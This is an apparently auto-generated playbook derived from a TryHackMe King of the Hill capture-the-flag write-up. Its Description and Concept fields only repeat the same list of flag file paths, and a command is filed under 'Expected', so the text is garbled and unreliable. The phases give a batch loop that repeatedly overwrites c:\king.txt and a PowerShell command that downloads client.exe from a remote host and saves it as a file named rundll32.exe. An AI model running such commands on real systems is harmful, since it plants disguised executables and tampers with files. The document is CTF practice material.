# H1: Medium KOTH Guide

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-B1EAAC4DE9D34843`
> Repository: ChrisPritchard/ctf-writeups
> Original path: tryhackme-koth/koth-h1-medium.md
> Source: https://github.com/ChrisPritchard/ctf-writeups/blob/44f7d6b618d32e84c253de469c92d5eaefad8602/tryhackme-koth/koth-h1-medium.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** TryHackMe
**Difficulty:** 

## Description

C:\Users\achilles\Desktop\flag.txt C:\Users\agamemnon\Desktop\flag.txt C:\Users\hector\Desktop\flag.txt C:\Users\helen\Desktop\flag.txt C:\Users\patrocles\Desktop\flag.txt

## Concept

C:\Users\achilles\Desktop\flag.txt C:\Users\agamemnon\Desktop\flag.txt C:\Users\hector\Desktop\flag.txt C:\Users\helen\Desktop\flag.txt C:\Users\patrocles\Desktop\flag.txt

## Objective

Reproduce the documented solution for H1: Medium KOTH Guide and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2

## Tools

file, docker, crackmapexec

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

Documented artifact:
:loop
attrib -r -a -h -s c:\king.txt
echo Aquinas > c:\king.txt
goto loop

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

**Expected:** powershell "(New-Object System.Net.WebClient).Downloadfile('http://{target_ip}:1234/client.exe','c:\users\administrator\music\rundll32.exe')"
attrib +r king.txt

## Source

- Repository: `ChrisPritchard/ctf-writeups`
- Path: `tryhackme-koth/koth-h1-medium.md`
- Commit: `44f7d6b618d32e84c253de469c92d5eaefad8602`
- URL: https://github.com/ChrisPritchard/ctf-writeups/blob/44f7d6b618d32e84c253de469c92d5eaefad8602/tryhackme-koth/koth-h1-medium.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
